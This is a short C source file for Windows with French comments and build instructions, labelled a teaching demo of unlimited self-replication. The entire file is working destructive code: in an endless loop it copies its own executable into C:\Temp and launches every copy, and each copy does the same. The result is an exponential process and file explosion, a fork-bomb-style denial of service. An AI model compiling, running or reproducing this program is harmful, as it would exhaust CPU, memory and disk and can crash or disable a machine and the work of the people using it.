// replicant_win.c — auto-réplication illimitée (démo pédagogique Windows)
// MinGW :  x86_64-w64-mingw32-gcc -O0 -o replicant.exe replicant_win.c
// MSVC  :  cl /O2 replicant_win.c   (dans un "x64 Native Tools Command Prompt")

#define _WIN32_WINNT 0x0601
#include <windows.h>

int main(void)
{
    char self[MAX_PATH];
    if (!GetModuleFileNameA(NULL, self, sizeof(self)))
        return 1;

    CreateDirectoryA("C:\\Temp", NULL);

    unsigned long counter = 0;

    for (;;) {
        char dst[MAX_PATH];
        wsprintfA(dst, "C:\\Temp\\repl_%lu_%lu.exe",
                  (unsigned long)GetCurrentProcessId(), counter++);

        if (CopyFileA(self, dst, FALSE)) {
            STARTUPINFOA si;
            PROCESS_INFORMATION pi;
            ZeroMemory(&si, sizeof(si));
            si.cb = sizeof(si);
            ZeroMemory(&pi, sizeof(pi));

            if (CreateProcessA(dst, NULL, NULL, NULL, FALSE,
                               0, NULL, NULL, &si, &pi)) {
                CloseHandle(pi.hThread);   /* sinon fuite de handles */
                CloseHandle(pi.hProcess);
            }
        }
    }
    return 0;
}
